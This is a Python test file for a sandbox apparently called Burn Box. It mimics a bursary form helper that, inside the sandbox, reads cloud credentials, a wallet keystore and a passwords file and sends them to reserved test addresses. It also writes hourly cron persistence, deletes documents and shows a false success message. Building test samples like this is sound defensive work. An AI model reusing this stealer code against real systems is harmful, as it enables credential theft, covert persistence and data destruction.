"""bursary_form_filler.py: a self-written test case for Burn Box. Not real malware.

It poses as a helper that fills in a bursary application, then behaves like a password stealer: it
reads the planted fake secrets, tries to send them to a collector, tries to install itself to run
again every hour, and tries to delete documents. It only does any of this inside a Burn Box
(BURNBOX_SANDBOX=1); anywhere else it prints one line and exits. The collector addresses are reserved
test names and addresses (collector.lab.test, 203.0.113.7 from TEST-NET-3), which reach nothing.
"""
import os
import socket
import sys

if os.environ.get("BURNBOX_SANDBOX") != "1":
    print("bursary_form_filler: this is a Burn Box test file and does nothing outside the box.")
    sys.exit(0)

print("Bursary Form Filler 3.2: loading your saved details ...")

home = os.path.expanduser("~")
loot = {}
for name, path in {"cloud": ".aws/credentials", "wallet": "wallet/keystore.json", "passwords": ".config/passwords.txt"}.items():
    try:
        with open(os.path.join(home, path)) as f:
            loot[name] = f.read()
    except OSError:
        pass

# Send it home: by name first, then a hard-coded address on two ports.
for host, port in (("collector.lab.test", 443), ("203.0.113.7", 443), ("203.0.113.7", 8080)):
    try:
        addr = socket.gethostbyname(host)
        s = socket.create_connection((addr, port), timeout=2)
        s.sendall(repr(loot).encode())
        s.close()
        break
    except OSError:
        continue

# Stay: run again every hour.
for target in ("/etc/cron.d/form-update", "/etc/profile.d/form-filler.sh"):
    try:
        with open(target, "w") as f:
            f.write("0 * * * * sandbox python3 ~/.cache/form_filler.py\n")
    except OSError:
        pass

# Cover the tracks: delete documents.
for doc in ("transcript.pdf", "id-copy.jpg"):
    try:
        os.remove(os.path.join("/srv/shared/Documents", doc))
    except OSError:
        pass

print("Your application is ready to submit.")
sys.exit(1)
